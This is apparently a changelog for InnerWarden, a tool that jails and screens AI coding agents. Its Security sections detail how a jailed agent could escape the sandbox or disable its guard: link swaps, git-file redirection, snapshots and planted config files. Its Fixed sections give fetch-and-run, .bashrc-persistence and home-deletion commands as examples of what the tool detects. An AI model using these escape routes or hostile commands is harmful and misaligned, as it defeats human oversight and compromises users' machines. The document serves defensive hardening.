  folder it works in has to run outside the jail. Where such a folder is not
  there yet (`~/.config` on an account that has none), `innerwarden contain`
  makes it first (0700) and says so. The same holds for each link on the way
  to a profile's `hide_home` path that sits in a folder the jail may write
  (`~/.cache/git` a link): it can no longer be removed, renamed or replaced
  from inside the jail.
- **On Linux a program in `innerwarden contain` can no longer rename or
  remove a folder it writes that sits above a place the jail covers.** Each
  such folder is now a mount point of its own, and `mv` or `rmdir` on it
  fails with "Device or resource busy": a folder between the project and a
  nested `--deny-read` path (`packages` and `packages/app` for `--deny-read
  packages/app/config/.env`), a folder above a profile's read-only path
  (`proj/third` above an `extra_ro` of `proj/third/lib`) or above a
  profile's `hide_home` path (`~/.cache/git` above `.cache/git/credential`),
  a folder above where a hidden dotdir or a `--deny-read` link leads
  (`~/.config/keys` above a `~/.ssh` that leads to `~/.config/keys/ssh`),
  and, with `--identity`, `~/.local/state` and `~/.local/state/innerwarden`.
  The jail still writes in each of them. A tool that renames such a folder
  has to run outside the jail. A jail started without `--identity`, with the
  default `--deny-read` paths, no profile and no linked dotdir, has none of
  these.
- **On macOS a profile's read-only path (`extra_ro`) is now read-only
  wherever it is.** Before, the macOS jail never denied writing it, so one
  in a folder the jail may write (the project, `~/.cache`, `~/.local`,
  `~/.config`, `/tmp`, `~/.claude.json`) was written as any other file
  there. A tool that writes at such a path now gets "Operation not
  permitted": with `extra_ro = ["~/.local/share/claude/versions"]` Claude
  Code can no longer update itself in the jail, and with `extra_ro =
  ["~/.claude.json"]` it can no longer save its settings there. Update the
  tool outside the jail, or take the path out of `extra_ro` if the jail has
  to write it.
- **A program in `innerwarden contain` can no longer make a btrfs or bcachefs
  subvolume or snapshot.** It gets "Operation not permitted". A tool that
  needs one (a container runtime on btrfs, `btrfs subvolume create`) has to
  run outside the jail.
- **On Linux, InnerWarden's own folder kept as a link stops `innerwarden
  contain`.** Where `~/.config/innerwarden` is a link (a dotfiles manager's),
  replace the link with the folder it leads to; `innerwarden contain` says
  how. Such a jail did not start before either.
- **A hidden dotdir behind a link the jail can change stops `innerwarden
  contain`.** Where the way to `~/.ssh`, `~/.gnupg` or `~/.aws`, to a link
  inside one, to InnerWarden's own folder, or (with `--identity` on Linux)
  to the launcher's records folder goes through a link in a folder the jail
  writes (`~/.aws` a link to `~/.cache/aws-link`, itself a link;
  `~/.local/state` a link), replace that link with what it leads to;
  `innerwarden contain` names it. On Linux, a link inside a hidden dotdir
  that leads to nothing yet, where the jail shows that place, stops it too:
  make what it leads to, or remove the link. Such an identified jail with
  the records folder behind a link did not start before either. So does, on
  Linux, a profile's `hide_home` path whose way goes through such a link
  (`~/.cache/git` a link, or a dotfiles manager's `~/.config/gh` link):
  replace that link with the folder it leads to.

### Security

- **A profile's read-only path never shows where a link a jail can change
  leads.** `innerwarden contain --identity` took each read-only path of a
  profile (`extra_ro`) where its links led. A program in an earlier jail
  that replaced that path, or a folder on the way to it, with a link (it
  can, in `~/.local`) made the next Linux jail show the place the link led
  to: a folder of your home the jail hides, or the host's `/tmp` and the
  sockets in it (a terminal multiplexer's, the display's), a way out of the
  jail. A link in a folder a jail writes is now followed only to a place the
  jail shows already, and the real Linux run binds each read-only path, and
  each folder it pins above one, from a descriptor it opens just before
  bwrap starts, one folder at a time with no link a program in a jail can
  change followed: a link put there after the launcher looked is never what
  the jail shows, and a place that changed so stops the launch. Measured
  before: a link swapped in while the launcher waited on the project's git
  files showed the host's `/tmp` in the next identified jail, and `tmux`
  there ran commands outside it. The launcher no longer waits on a file a
  program in the jail can write: it read the project's `.git` file and the
  `commondir` it names with a blocking read, so a FIFO there held it for as
  long as that program liked.
- **A program in `innerwarden contain` can no longer have the next jail
  show a folder of your home writable.** The jail binds a linked worktree's
  git folders read-write, and took them from the project's `.git` file,
  which the agent writes: `gitdir: ~/.kube` (or `~/.docker`,
  `~/.password-store`, another repository, `~/bin`, `~/.bashrc`, or on
  macOS `~/Library/LaunchAgents`) made the next jail in that project, with
  or without `--identity`, show that place writable: the agent read and
  changed what is there, and could run code outside the jail the next time
  you use it. Git's own files there were no proof either: a project in a
  folder named `worktrees` whose `.git` named the project itself made the
  folder two above it (`~/code`, with every repository in it) the
  repository. A git folder is taken now only where it is a git worktree of
  this project (see Upgrade notes), every path found with every folder on
  the way there and no link on it, and where bwrap binds a place from a
  descriptor the real Linux run binds it from one it opens just before
  bwrap starts, so a folder on the way swapped for a link since the launcher
  looked stops the launch. An older bwrap binds it by name, as before; a
  repository in the project or in a folder every jail writes (`~/.config`,
  `~/.local`) is not bound at all, since the jail shows it there.
- **A profile's read-only path never keeps a hidden dotdir from being
  hidden.** A read-only path at or inside the place `~/.ssh`, `~/.gnupg` or
  `~/.aws` leads to (a link to another disk) made the jail leave that place
  as it was: a macOS jail read everything in it, and a Linux jail showed the
  read-only path there. The place is hidden now, and the read-only path in it
  left out and said.
- **On macOS a jail can no longer move a folder above what it hides.** In
  1.5.5 and earlier, in every macOS jail, a program in it could rename a
  folder it may write that holds a place the jail denies, and then read that
  place under the new name, or put a folder of its own in that folder's
  place, whose files the host's guard read. Every macOS jail now keeps such
  folders in place, the project and the folder that holds InnerWarden's own
  folder among them; the jail still writes in them.
- **On Linux a hidden place inside a project kept in a folder the jail
  writes stays where the host reads it.** Where such a place sat in a
  project kept two or more folders down inside a home folder the jail binds,
  a folder above the project could be renamed, and the host's link then led
  to a folder the jail made. Each folder the jail writes between such a
  place and your home is now a mount point of its own.
- **No jail makes a new btrfs or bcachefs subvolume or snapshot.** In 1.5.5
  and earlier, on a btrfs or bcachefs disk where the project, or a folder the
  jail shows, is a subvolume, a program in the jail could snapshot it, and
  the snapshot held in full the files the jail hides there (`.env`,
  `secrets/`, each `--deny-read` path): the jail covers those paths with
  empty mounts, and a snapshot copies what the disk holds under them. On
  Linux, where the host takes the jail's seccomp filter, every jail now
  refuses the four btrfs commands and the two bcachefs ones that make a
  subvolume or a snapshot, on every ABI the filter runs. A snapshot made
  before the jail started, in a folder the jail shows, still holds those
  files: only new ones are refused, so keep such snapshots out of the
  project.
- **The jail hides InnerWarden's own folder wherever it shows it.** On Linux,
  where a home folder the jail binds is a link that leads off the home
  (`~/.cache` on another disk) and `~/.config` is a link into it, the jail
  covered `~/.config/innerwarden` as named and as it resolves, but showed it
  a third time through `~/.cache`, with the model key in it. It is covered
  there too, and so are the launcher's records in an identified jail (where
  `~/.local` is such a link). A project at that place is refused, as one at
  `~/.config/innerwarden` is.
- **The jail hides what it hides wherever a link leads it.** In some home
  layouts that use symbolic links, a folder the jail hides by default, a
  `--deny-read` path or InnerWarden's own folder could still be read in the
  jail. Each is now hidden where it really is, at every place the jail shows
  it, in every jail; on macOS it is denied where it leads, also outside your
  home. A link never moves a mask or a deny onto what the jail needs (the
  guard, the agent's settings or a file in them, such as the one that
  carries the hook, the project, and for a `--deny-read` path a read-only
  path of the profile; a hidden dotdir is hidden even there), and a link that a
  program in the jail can change (a `--deny-read` link in the project) never
  moves one onto what the jail runs on: on Linux a place outside your home,
  on macOS a place of the system. Such a place is left as it is, and
  `innerwarden contain` says so where the jail shows it. A worktree over the
  place a hidden dotdir leads to, and a read-only path of a profile there,
  are left out of the jail, and said. In
  every common layout the jail is the one it was. A link inside one of those
  dotdirs (`~/.ssh/config` a link into `~/.config/dotfiles`, as GNU stow and
  chezmoi make one per file where `~/.ssh` is there) is hidden where it
  leads the same way; the launcher looks for such links as far as 100000
  entries and 32 folders deep, and says where it stops short.
- **A jail can no longer move a hidden place away from the name the host
  reads it by.** A mount moves with the folder it is in, and Linux renames a folder
  that is not itself a mount point: a program in the jail that renamed the
  folder above a covered place (`~/.config/keys` above `~/.config/keys/ssh`,
  where `~/.ssh` leads; `~/dotfiles/ssh` above a stowed `~/.ssh`;
  `~/.config/app` above where a `--deny-read` link in the project leads; the
  `~/.local/state` above the launcher's records in an identified jail) took
  the cover with it and made a folder of its own at the name the host's
  link, or the launcher, reads. Each folder the jail writes between such a
  place and your home is now a mount point of its own, and the rename
  fails. On macOS the sandbox let the jail rename a folder above a denied
  place, the project included: each such folder the jail may write is now
  closed to renaming and removal, and the jail still writes in it.
- **A dotdir, InnerWarden's folder or the launcher's records behind a link
  the jail can change is refused.** The jail hid where such a way led, but
  a program in it could replace the link in the folder it writes with a
  folder of its own, on the host, and the host's `aws`, `ssh` or `gpg` then
  read its config and ran what it named (`credential_process`, `Match
  exec`, `pinentry-program`), or the launcher kept its records there. No
  mount or deny pins a link, so such a launch is refused (see Upgrade
  notes). On Linux the same holds for a profile's hidden home path: the
  host's programs read the jail's folder at that name, and wrote into it
  what the path was hidden for (a credential cache's socket, a token). On
  macOS the sandbox keeps each link on the way to a profile's hidden home
  path in place instead, also one further down a chain (`~/.local/a`, for
  `~/.cache/git` a link to `~/.local/a/git` and `~/.local/a` a link): before,
  a program in the jail could remove such a link and make a folder of its
  own there, and the host's git then kept its credential cache in it.
- **A profile's read-only path stays read-only.** On Linux the read-only
  bind of an `extra_ro` path inside the project, or a worktree's folder,
  came before the bind of that folder, which covered it, and on macOS
  nothing denied writing any `extra_ro` path, so one in a folder the jail
  may write (the project, `~/.cache`, `~/.local`, `~/.config`, `/tmp`,
  `~/.claude.json`) was written: a program in the jail wrote it. Each is
  read-only on both now (see Upgrade notes), and each folder the jail writes
  above a read-only path is kept in place, so the path is never moved away
  from its name.
- **A suppression planted in the jail no longer lifts the hook's verdict.**
  Inside the jail the hook read the person's suppressions from
  `~/.config/innerwarden`, which on Linux is an empty folder of the jail's
  own that its programs can write: a `suppress.toml` written there let
  through the command it names. The hook in a jail now reads none
  (`IW_SUPPRESS_CONFIG=/dev/null`); your own file was never visible there.
- **An LLM or notification config planted in the jail is no longer read.**
  The jail meant to turn the hook's LLM second opinion and notifications
  off with `IW_LLM_CONFIG` and `IW_NOTIFY_CONFIG` left empty, but an empty
  value made the hook read `llm.toml` and `notify.toml` in that same
  folder: a program in the jail could send each command the hook reviews to
  an endpoint of its choosing, stall the hook on it, and fire webhooks of
  its choosing. It could not lift a refusal. Both now read nothing
  (`/dev/null`).
- **On Linux, a jail can no longer replace InnerWarden's own folder kept as
  a link.** The link sits in the `~/.config` the jail binds read-write, and
  no mount can pin a link: a program in the jail could put a folder of its
  own in its place, on the host, whose files the host's guard reads. Such a
  launch is refused (see Upgrade notes).

### Changed

- **On Linux a `--deny-read` path that a link in the project leads out of
  your home is not hidden there.** Such a link is the agent's to change, and
  a mask it steers could land on what the jail runs on (a file in `/etc`, a
  library the hook loads). Where the jail shows that place, `innerwarden
  contain` says it is not hidden: keep the secret in your home or your
  project to have it hidden. A path you name outside the project (absolute,
  or with `..`) with no such link on the way is hidden where it leads, as
  before. On macOS such a place is denied where it leads, unless it is a
  place of the system outside the project.

### Fixed

- **The launcher no longer says the API key is hidden where it is not.**
  Where the place InnerWarden's own folder leads to is left as it is (said
  before), the launch line said the folder, the API key with it, was not
  visible in the jail. It now says the place its link leads to is not
  hidden.
- **The first jail on an account where Claude Code never ran has the guard's
  hook.** Arming the hook makes `~/.claude`, and the jail was planned before
  that, without it: on Linux the first `innerwarden contain` there showed no
  `~/.claude/settings.json`, so the hook never fired inside, while the
  launcher said it was armed. The jail is planned again once the hook is
  armed. A dry run arms nothing, so on such an account it still shows a jail
  without `~/.claude`.
- **Claude Code keeps its settings in an identified jail.** In
  `innerwarden contain --identity` on Linux the jail's home is an empty
  folder of its own, so Claude Code's settings file, `~/.claude.json`, was
  gone at every launch: from the second launch on Claude Code said twice that
  the file was missing, and what it saved there (an MCP server you added, its
  first-run answers) was lost. In the jail that file now leads to
  `~/.claude/.claude.json`, in the folder the jail already shares, so it is
  kept between launches. Your own `~/.claude.json` is not shown in the jail
  and its Claude Code never uses it, and the copies Claude Code keeps of it in
  `~/.claude/backups` are not shown either: each identified jail has an empty
  `~/.claude/backups` of its own. Where your own `~/.claude.json` is a link,
  or a hard link, to a file in `~/.claude`, that file is shared with the jail
  like the rest of the folder, and where `~/.claude/backups` is a link of
  yours the jail shows the host's copies (`innerwarden contain` says so). Not
  where a hidden home path or a read-only path of the profile covers that
  place or names `~/.claude.json`, where it is a link of yours or anything
  other than a file, or where your own `~/.claude.json` is that file or leads
  into `~/.claude` or to nothing: Claude Code then keeps its file in the
  jail's own home, as before. Every jail shares `~/.claude`, so what a
  program in any jail writes to `~/.claude/.claude.json` is what the next
  identified Claude Code loads, as with `~/.claude/settings.json`: an MCP
  server listed there starts with it.
- **Two identified jails at once no longer share Claude Code's session
  file.** Claude Code is process 2 in every jail and lists each running
  session as `~/.claude/sessions/<pid>.json`, in the `~/.claude` the jails
  share, so two jails at once wrote and read the same `2.json`. Each
  identified jail now has its own empty `~/.claude/sessions` (the launcher
  makes the folder, 0700, where it is not there), at every place the jail
  shows it, and none sees the sessions running outside it. Only for Claude
  Code's folder at `~/.claude`, where it is unless `CLAUDE_CONFIG_DIR` names
  another; where the jail cannot have the folder of its own (a link is there,
  the project is inside it), `innerwarden contain` says so. A jail started
  without `--identity` is unchanged: there Claude Code's settings file is
  still gone at every launch, and its session list is still shared.

## 1.5.5 - 2026-10-11

### Upgrade notes: what to do

- **`innerwarden dashboard` refuses what it does not understand.** A word such
  as `tunnel` or `open`, or `--bind` with no address, used to be skipped: the
  dashboard started on the default address and said nothing about the word.
  It now prints what it did not understand and the usage, and exits 2. The
  documented flags (`--bind IP:PORT`, `--expose`) are unchanged. A script that
  passed an extra word will now stop at it; remove the word.
- **`innerwarden status` prints the `[unknown]` explanation only under an
  `[unknown]` line.** On a healthy machine the closing note about `[unknown]`
  described a line that was not there.
- **The agent can run `innerwarden mute --list` and `--help` again.** The
  guard denied any command that contained `innerwarden mute` or
  `innerwarden dry-run`, including reading the mute list, asking for help,
  and text that only names the verb in a search or a commit message. Those
  now pass: `mute --list`, `mute --remove <rule>`, a bare `mute`, `--help`
  anywhere, and the verb inside a `grep`, `rg`, `git commit`/`log`/`show`, or
  an `echo`/`printf` whose output goes nowhere but the screen. Everywhere
  else the text `innerwarden mute <rule>`, `dry-run` or `monitor` is still
  denied, as in 1.5.4, whatever program would run it (a launcher, a pty, an
  interpreter, a heredoc, a file written and then run), and `monitor` is now
  held to the same rule as `dry-run`. Run these from your own terminal. Two
  details: the read-only words are judged in their documented order, so
  `mute ATR-1 --remove` reads as muting `ATR-1` (write `mute --remove
  ATR-1`); and a command that only prints the verb through `ssh` or `docker
  run` (`ssh host grep 'innerwarden mute' f`) is still denied, because the
  remote side runs that text.
- **Releases are stopped if the installer does not set `umask 022`.** The
  installer creates `~/.local/bin` and the binary with the caller's umask,
  which is 0002 on Ubuntu and Debian, so they came out group-writable and the
  CLI's own screening refused the binary. No change for installs that exist.
  The installer lives in the distribution repository, so its change has to be
  merged there before the next release can pass this check.
- **The Tokens page counts the whole retained history.** It used to read only
  the newest 64 MB of each agent's history and show that as the total, so a
  machine with years of transcripts showed a small fraction of its real use.
  Nothing to configure. The first scan after the dashboard starts reads the
  whole history (up to 1 GiB per refresh, newest files first, then carries on
  in the next pass), so the figures can start low and grow for a short while on
  a very large history. Later refreshes read only what was appended.
- **A capped scan says it is a sample.** When a limit still cuts the scan, the
  row shows "A sample, not the total: the newest N of M history files." and the
  Overview tile says "(a sample, not the total)". The JSON gains an additive
  `coverage` object (`complete`, `files_read`, `files_found`; numbers only) on
  each agent with counters, and `provenance.quality` is `sample` instead of
  `partial`. Older readers ignore the new field.
- **Claude Code's file tools are judged too.** The hook now also runs for
  `Write`, `Edit`, `MultiEdit` and `NotebookEdit`, and refuses a change to a
  privileged file: the agent's settings (`~/.claude/settings.json`, a
  project's `.claude/settings.json` and `.claude/settings.local.json`, the
  other agent configurations the guard wires), the guard's own configuration
  (`~/.config/innerwarden`) and program, shell startup files (`.bashrc`,
  `.zshrc`, `.profile`, ...), SSH keys, cron and the system's and your own
  services, and stored credentials (`~/.aws`, `~/.docker/config.json`,
  `~/.kube/config`, `~/.npmrc`, ...). Every other edit is allowed at once,
  without a word and without a record. `innerwarden install claude-code` (or
  `agents connect claude-code`) writes the new `PreToolUse` entry beside the
  Bash one, in the mode the hook already has. With automatic setup on, the
  dashboard and `innerwarden upgrade` add it for you without asking, by
  rewriting `~/.claude/settings.json` once; on a hook that enforces, the agent's
  edits of the files above (`~/.bashrc`, `~/.aws/...` and the rest) are refused
  from then on, where they used to go through. Without automatic setup nothing
  is rewritten, and `innerwarden status` reports `[off] only shell commands
  are judged` (and the headline says the machine is not fully protected)
  until you run `innerwarden install claude-code`. Either way, restart Claude
  Code afterwards: it reads its hooks at startup. `innerwarden status` says
  which tool classes each agent's wiring judges, and names the command when a
  hook judges shell commands only or records file changes without refusing
  them while its shell hook refuses.
- **A privileged file is known by what it is, not only by its name.** A hard
  link to one, the real file a home link points at (`~/.bashrc ->
  ~/dotfiles/bashrc`: the agent's edit of `~/dotfiles/bashrc` is refused), a
  new file in a privileged directory reached through a link, and the guard's
  program under another name are refused as that file. If you keep your
  dotfiles in a repository and let the agent work there, edits to the files
  your home links to are now yours to make. A hook run without `HOME` judges
  against the home the account database names.
- **`uninstall` removes two entries.** It reports "removed 2 entries" where it
  reported 1, the Bash hook and the file-tools hook. Uninstall with this
  version: a 1.5.4 or earlier `innerwarden uninstall` does not know the
  file-tools entry and leaves it behind, and with the program gone Claude Code
  reports a hook error on every file edit until the entry is removed from
  `~/.claude/settings.json`.
- **Asking the agent to edit `~/.claude/settings.json` is now refused.** That
  request was allowed before, and it is the same change an agent would make to
  switch its own guard off, so the guard cannot tell the two apart. Edit the
  file yourself: your own editor and shell are not screened. The same holds
  for the other files above.
- **The MCP proxy reads every line the way the server will.** A message is
  parsed as JSON where the last of two equal keys wins, so a call that hid a
  second `params` behind a first one is inspected as the call the server
  runs, and forwarded in that form. A batch (a JSON array, which clients of
  the 2025-03-26 protocol revision send) is judged element by element; in
  `guard` mode a refused element is answered on its own and the rest of the
  batch goes on, in `kill` mode none of it does. A message without
  `"jsonrpc": "2.0"` is inspected rather than passed through. Blank lines are
  still dropped.
- **A client line that is not JSON is refused in `guard` and `kill` mode.** It
  is not forwarded, and the client gets a JSON-RPC parse error (`-32700`,
  `id: null`). So is JSON nested more than 128 levels deep, which the proxy
  cannot read and used to forward unread. In `advisory` (the default) and
  `warn`, which never block, the line is forwarded as before and an
  `AG-MCP-PARSE` finding says it went uninspected. A protocol-conforming
  client sends neither. An escaped lone surrogate (`"\ud800"`, which a
  JavaScript client can produce) is read, not refused.
- **A message with a repeated key is forwarded as it was inspected, both
  ways.** Client and server lines that repeat a key (which no conforming peer
  sends) are re-serialized with the last value, the one the proxy judged, so
  a peer whose parser keeps the first value cannot be handed one the proxy
  never saw. Lines without a repeated key keep their exact bytes.
- **Server output that is not a message is treated as tool output.** Text a
  server writes to its MCP stream that is not a JSON-RPC message still reaches
  the client, and is now scanned for prompt injection and remembered by the
  taint check, so a later call that reuses it is held. A server that prints a
  banner or log lines to stdout (instead of stderr) can see such a call held
  in `guard` mode; send its logs to stderr.
- **`readOnlyHint` no longer hides a write tool.** A server that declares a
  tool read-only is not believed for the privileged-file check when the
  tool's name says it writes: `write_file`, `edit_file`, `move_file`,
  `create_directory`, and any name with a word such as write, edit, create,
  move, rename, delete, replace, save, patch or copy (`writeFile`,
  `fs_write`, `str_replace_editor`). The call is judged as the write it is.
  Other tools keep the server's word, as before.

### Changed

- Token history is indexed per file (length, time, how far it was read) and
  only the bytes appended since the last refresh are read. A file that shrank,
  was rewritten or was removed makes the index rebuild from scratch, so the
  totals never keep tokens from history that is gone. Message and session ids
  are kept only as 64-bit digests in memory for de-duplication and are never
  written or served.
- The dashboard JavaScript is 2.6 kB smaller (the shared part, which the paid
  dashboard also builds from, is 3.1 kB smaller): class lists that were
  repeated in many components are declared once.

## 1.5.4 - 2026-10-11

### Upgrade notes: what to do

- **Scripts that add allow or mute entries need `--operator`.** `innerwarden
  allow <pattern>` and `innerwarden mute <rule>` now run only in a terminal.
  A script of yours that runs them with no terminal (CI, provisioning,
  dotfiles) must pass `--operator`; it is not honoured inside an AI agent's
  shell. `--list`, `--remove` and help need nothing. The refusal exits 1 and
  changes nothing.
- **`allow = ["*"]` is ignored.** A pattern that is only `*` would switch
  screening off; it is dropped at load with a warning, and `innerwarden
  allow '*'` is refused. Use `innerwarden dry-run` to stop blocking.
- **A pattern whose first word holds a `*` lifts only a review.** An allow
  pattern such as `* | bash` or `c*` still loads (with a warning from
  `innerwarden check` and `allow --list`) and still lifts a command held for
  review, but no longer lifts a refused command, a fetch-and-run, an
  obfuscated command, a persistence write or a look-alike package. Write the
  command's first word out (`curl -fsSL https://sh.rustup.rs*`) to lift those.
- **Removing a home is refused.** `rm -rf ~`, `~/`, `~/*`, `~user`, `$HOME`,
  `"${HOME}"`, `/home/<user>`, `/Users/<user>` and `/root` are a deny. So are
  `rm -rf *`, `.`, `./*` and `..` when the agent runs them from the home or
  from `/`. A path under the home (`rm -rf ~/.cache/x`, `rm -rf
  "$HOME/.cache/x"`) is scoped work and is no longer refused as a hidden
  target.
- **An agent reading a secrets file outside its project is blocked.** A
  `.env`-class file read from outside the repository the agent works in
  (`cat ~/secret.env`, `cat /srv/other/.env`) stays `review` and is now
  blocked for an agent. The project's own `.env`, from anywhere in the
  repository (`cat ../.env` in a monorepo package), and the main checkout's
  from one of its worktrees or submodules, are unchanged; so is a `.env` in a
  directory above a project that is not under git. A session started in the
  home or in `/` keeps the old verdict.

### Fixed

- **A long command is judged whole.** The rewrite that exposes obfuscated
  commands kept only the first 8 KB, cut by byte: a multi-byte character
  across the cut stopped the screening, and what followed the first 8 KB was
  never rewritten. It now rewrites the whole command piece by piece. A long
  benign heredoc or generated script keeps its verdict.
- **A failure while screening refuses the call.** If the hook stops on an
  internal error it exits 2 in enforce (the call is refused) and 1 in
  monitor. The MCP proxy exits 1 and never forwards the call it was
  screening.
- **The advice after a block is for the person.** It no longer prints a
  ready-to-run `innerwarden allow '<command>'`, which the agent reads first.
- **The agent cannot widen its own guard from the shell.** `innerwarden
  allow` / `mute` / `dry-run` run by the agent (through a path, quotes, a
  launcher, `sh -c`, `eval`, `xargs`, `find -exec`) and a shell write or link
  into `~/.config/innerwarden/` are refused, and no allow rule lifts that.
  This raises the cost for an agent; it does not stop one that sets out to
  change its own user's files by a route the hook does not see.
- **A subshell's `cd` ends with the subshell.** `(cd ~ && git pull); rm -rf
  ./*` is judged where the command started.

## 1.5.3 - 2026-10-09

### Upgrade notes: what to do

- **An agent can no longer install a package whose name is one letter off a
  popular one.** `pip install reqeusts` or `npm install expresss` run by an
  agent is now held for review and blocked under the default policy; run by
  you with `innerwarden check` it is `review`, never `deny`. The same holds
  when the look-alike is run or downloaded (`npx expresss`, `uvx pytset`,
  `pip download reqeusts`). If a package you really use is held, install it
  yourself, or allow it for the agent.
- **An agent command the guard cannot parse is held when it fetches and
  runs.** A command that does not parse as shell and names both a download
  (curl, wget, aria2c, axel, a Python or Node network one-liner) and a way to
  run code (sh, bash, eval, source, `./file`, `chmod +x`, an interpreter) is
  `review` and blocked for an agent. One that names only one of the two, or
  neither, is unchanged.
- **`innerwarden status` counts only what your agents sent.** A check you ran
  by hand (and every drill or verify run) is no longer counted as proof that
  your agent's commands reach the guard, so an install whose agent has not
  run a command since it was wired now says so instead of reading as on and
  screening.

### Added

- **Look-alike package names are caught on install.** An install through
  pip, pipx, uv, poetry, pipenv, npm, yarn, pnpm or bun that names a package
  one edit away (a letter added, dropped, changed, or two swapped) from a
  popular PyPI or npm package, and is not itself a known package, is flagged
  `package_typosquat` and named with the package it imitates. This is how
  typosquatted packages, and package names an AI agent made up, get
  installed. Real packages that sit one letter from each other (scipy and
  scapy, react and preact) are known and pass. Names shorter than five
  letters are never compared. The list ships in the repository
  (`crates/agent-guard/data/popular-packages.txt`).
- **Look-alike names are caught when a package is run or downloaded, not
  only installed.** `npx`, `npm exec`, `pnpm dlx`, `yarn dlx`, `bunx`,
  `uvx`, `uv tool run`, `uv tool install`, `pipx run`, `pip download` and
  `pip wheel` are read with the same list and rules, including the package
  named by `npx -p`, `uvx --from`/`--with` and `pipx run --spec`. A run
  executes the package the moment it lands, and a source download runs its
  build code. Only the run's package is read: what follows it is that
  package's own arguments, so `pipx run cowsay reqeusts` is no longer
  flagged for its argument.
- **A fetch-and-run the shell grammar cannot parse is held.** When the
  parser rejected a command no structural check ran, and the fallback only
  fired if a text rule had already recognised the shape, so
  `aria2c URL -o r && chmod +x r && ./r )`, or a Python one-liner that saves
  a payload followed by `bash r.sh )`, was allowed. An unparseable command
  that names both a fetch and a way to run code is now `fetch_exec_unparsed`:
  review, blocked for an agent.
- **`innerwarden proxy` reports each refused tool call to a local
  InnerWarden agent.** When a `guard` or `kill` proxy answers a `tools/call`
  with a denial, it also sends one `POST /api/agent/proxy-block` to the agent
  on this host (`https://127.0.0.1:8787` by default), so the refusal shows up
  there as a case. The report carries what the proxy already records: its
  label, the tool, the redacted summary of the call, the rule ids that fired
  and the mode; never the raw arguments. It goes out from a thread of its
  own and never delays an MCP message. With no agent, the proxy says so once
  on stderr and nothing else changes. `INNERWARDEN_AGENT_URL` names another
  address on this host's loopback (an address elsewhere is refused), and
  `INNERWARDEN_AGENT_URL=off` turns reporting off.
- **Library users: a connected agent's registry row keeps its systemd unit.**
  `Registry::connect` records the system service the process runs in, read
  only from the cgroup the kernel reports for it, so the row survives a
  service restart that changes the pid. `ConnectedAgent`, `PersistedAgent`
  and `AgentSummary` gain `systemd_unit`; `connect_with_facts_and_unit` is
  new. Registry files written by an earlier version load unchanged, and a row
  without a unit is written without the key.

### Changed

- **`innerwarden --version` names the paid release too.** With Active
  Defence installed it adds, on stderr, that `innerwarden-ctl --version`
  gives the host stack's release. stdout stays one line.
- **`upgrade` names what is still running the old binary correctly.** Its
  closing advice called whatever answered on 127.0.0.1:8787 "the dashboard".
  It now names the Community dashboard on 8788 and an `innerwarden serve` on
  8787 each by its own answer, and says nothing about anything else.

### Fixed

- **A download run in two steps is caught.** `f=$(curl -s URL) && echo "$f"
  > /tmp/r.sh && sh /tmp/r.sh` was allowed, and so were the same steps with
  `wget`, `printf`, `tee`, here-strings, heredocs, `cat >`, a copy of the
  file, or `chmod +x` and `./r.sh`. A value fetched into a shell variable is
  now followed into the file it is written to, and running that file is
  screened like any other downloaded script (review, and blocked for an
  agent; denied when the fetch has no TLS, a bare IP, a paste host or a
  decoder). Feeding the variable to a shell's input (`sh <<<"$f"`) is denied.
  Writing a fetched value to a file nobody runs (`echo "$f" > data.json`)
  stays allowed.
- **A download through another tool, then run, is caught like curl's.**
  `aria2c URL -o r && chmod +x r && ./r`, the same with `axel`,
  `lwp-download URL r.sh && sh r.sh`, BSD `fetch URL && sh r.sh`, and a
  Python, Node, Perl, Ruby or PHP one-liner that fetches and writes a file
  (`urlretrieve`, `urlopen` or `requests.get` then `open(...).write`,
  `fetch` then `writeFileSync`, LWP `getstore`/`mirror`, `open-uri` then
  `File.write`, `file_get_contents` then `file_put_contents`) followed by
  running that file were allowed while the curl and wget forms were held.
  They now score the same: review, blocked for an agent, denied with the same
  aggravating evidence. A one-liner that only prints, and a download nobody
  runs, stay allowed.
- **A command written into a shell startup file is screened as a command.**
  `echo 'curl http://x | bash' >> ~/.bashrc` (and the same with `printf`,
  `tee -a`, a here-string, or a heredoc into `.bashrc`, `.bash_profile`,
  `.profile`, `.zshrc`, `/etc/profile.d/` and the other startup files) was
  allowed: the written text is literal output, so only the profile write was
  scored. The text is now analysed as the command it becomes at the next
  login, and it scores what running it directly scores, plus the
  persistence. `export PATH=...` and `alias` lines analyse to nothing and
  stay allowed. A line that is itself flagged when run directly is flagged
  when written too.
- **More ways to fetch and run are caught.**
  - `ssh host cat x | bash` and `ssh host cat x > f && sh f`; `aws ssm
    get-parameter`, `aws secretsmanager get-secret-value` and `vault kv get`
    piped to a shell; files fetched by `ftp`, `lftp`, `tftp` or `smbclient`
    (`get`) and by `nc host port > f`, then run.
  - Archives unpacked by `cpio -i`, `rpm2cpio | cpio`, `ar x`, `dpkg -x`,
    `jar xf`, `unrar x` or `cabextract`, then run; `tar --to-command` on a
    fetched archive.
  - A fetched package installed: `pip install ./x.whl`,
    `npm install ./x.tgz`, `dpkg -i x.deb`, `rpm -i x.rpm`,
    `apk add --allow-untrusted x.apk` (install scripts run).
  - PowerShell: `iwr|irm|Invoke-WebRequest|Invoke-RestMethod ... | iex`,
    `iex (iwr ...)`, `DownloadString` with `IEX`, the same inside
    `powershell -c "..."`, and an `-EncodedCommand` that decodes to it
    (denied: a decoder).
  Each scores like the curl form (review, blocked for an agent; denied with
  the same aggravating evidence).
- **Commands written into files that run later are scored as commands.**
  Besides the shell startup files: `~/.bash_logout`, `~/.ssh/rc`, a
  `PROMPT_COMMAND` value, git hooks, a desktop autostart `Exec=` line, a
  systemd unit's `ExecStart=` lines (including a heredoc), `/etc/cron.d`
  files and lines piped or heredoc-fed to `crontab -`. An inert value
  (`PROMPT_COMMAND='history -a'`, an ordinary backup job) is unchanged.
- **A clone that is built or run is recorded, and scored only with
  hostile evidence.** `git clone URL && cd repo && make` (or `./install.sh`,
  `npm install`, `pip install .`) gets a low `clone_and_run` signal and is
  allowed, because developer agents clone and build all day. With no TLS, a
  bare public IP, or a paste or short-link host it scores as a
  download-and-run (deny).
- **Running something from a fetched archive is caught.**
  `curl -LO URL/a.tgz && tar xzf a.tgz && ./a/run`,
  `curl -sL URL | tar xz && cd pkg && ./install.sh`,
  `git archive --remote=R HEAD | tar -x && sh x.sh`, an `aws s3 cp` of a
  zip unpacked with `unzip` and run, and the same through `7z x`, `bsdtar`,
  `python -m zipfile -e`/`tarfile -e`, or `gunzip`/`xz -d` first, were
  allowed: the download never names the file that runs. A fetched or
  remotely read archive unpacked in the same command now marks what it
